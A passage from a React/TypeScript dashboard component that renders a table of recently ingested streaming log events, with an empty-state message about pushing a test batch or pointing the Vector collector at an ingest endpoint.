                          No live streaming batches received yet. Click “Push Test Vector Batch” or point Vector at /api/streaming/ingest.
                        </td>
                      </tr>
                    ) : (
                      (streamingStatus?.recentEvents ?? []).map((rec) => (
                        <tr key={rec.id}>
                          <td className="py-3 pl-6 pr-3 font-mono font-semibold text-blue-600 dark:text-blue-400 whitespace-nowrap">
                            {rec.id}
                          </td>
                          <td className="py-3 px-3 font-mono text-slate-500 dark:text-slate-400 whitespace-nowrap tabular-nums">
                            {rec.ingestedAtUtc.slice(11, 19)}Z
                          </td>
                          <td className="py-3 px-3 font-mono text-slate-700 dark:text-slate-300 whitespace-nowrap">
                            {rec.collector} · {rec.host}
                          </td>
                          <td className="py-3 pl-3 pr-6 font-mono text-slate-600 dark:text-slate-300 max-w-md truncate">
                            {rec.raw}
                          </td>
                        </tr>
                      ))
                    )}
                  </tbody>
                </table>
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>
    </div>
  );
};
